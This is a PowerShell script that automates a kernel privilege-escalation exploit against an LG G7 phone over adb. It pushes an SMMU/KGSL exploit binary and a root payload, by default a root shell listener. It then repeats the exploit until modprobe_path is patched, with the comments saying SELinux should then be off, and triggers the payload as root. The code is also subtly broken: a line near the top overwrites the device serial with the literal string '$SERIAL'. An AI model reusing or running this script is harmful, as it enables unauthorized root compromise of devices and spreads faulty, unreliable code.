$SERIAL = if ($env:ADB_SERIAL) { $env:ADB_SERIAL } else { YOUR_DEVICE_SERIAL }
# Per-boot root automation for the LG G7 (LM-G710TM).
# Runs the SMMU exploit grind until a run patches modprobe_path, then triggers
# the kernel helper. Everything used here lives in /data/local/tmp, so it
# survives reboots; only the root itself is per-boot.
#
# Usage:
#   .\root_run.ps1                      # default payload = root shell listener
#   .\root_run.ps1 -Payload <script.sh>  # custom root payload
#   .\root_run.ps1 -Attempts 300
#   .\root_run.ps1 -TriggerOnly         # modprobe already patched this boot
param(
    [string]$Payload  = "$PSScriptRoot\root_shell.sh",
    [int]$Attempts    = 150,
    [string]$Report   = 'rs_report',
    [switch]$TriggerOnly
)

$ErrorActionPreference = 'Continue'
$SERIAL = '$SERIAL'
$ROOT   = Split-Path $PSScriptRoot -Parent          # lab\
$BIN    = Join-Path $ROOT 'gpu\kgsl_smmu_reclaim'

function Say($m) { Write-Host "[root_run] $m" }

if (-not $TriggerOnly) {
    Say "pushing exploit and payload"
    adb -s $SERIAL wait-for-device
    adb -s $SERIAL push $BIN /data/local/tmp/kgsl_smmu_reclaim | Out-Null
    adb -s $SERIAL push $Payload /data/local/tmp/mp | Out-Null
    adb -s $SERIAL shell "chmod 755 /data/local/tmp/kgsl_smmu_reclaim /data/local/tmp/mp"

    Say "grinding ($Attempts attempts) for a modprobe_path patch"
    $env:NATTEMPTS = "$Attempts"; $env:NW = '16'; $env:NJ = '64'
    $env:CHURNP = '64'; $env:PSIZE = '768'; $env:EXTRA = 'S4_WALK=1'; $env:NOREB = '0'
    $out = & powershell -NoProfile -ExecutionPolicy Bypass -File (Join-Path $PSScriptRoot 'smmu_stage4_grind.ps1')
    $hit = ($out | Select-String -Pattern 'MODPROBE path now' | Select-Object -First 1)
    if (-not $hit) {
        Say "no modprobe hit in this batch - run again (the exploit is a lottery)"
        exit 1
    }
    Say "modprobe_path patched; SELinux should be off in this boot"
}

Say "triggering the kernel helper"
adb -s $SERIAL shell "rm -f /data/local/tmp/$Report; /data/local/tmp/dummy; sleep 3; cat /data/local/tmp/$Report 2>/dev/null"
Say "enforce now: $(adb -s $SERIAL shell 'cat /sys/fs/selinux/enforce')"
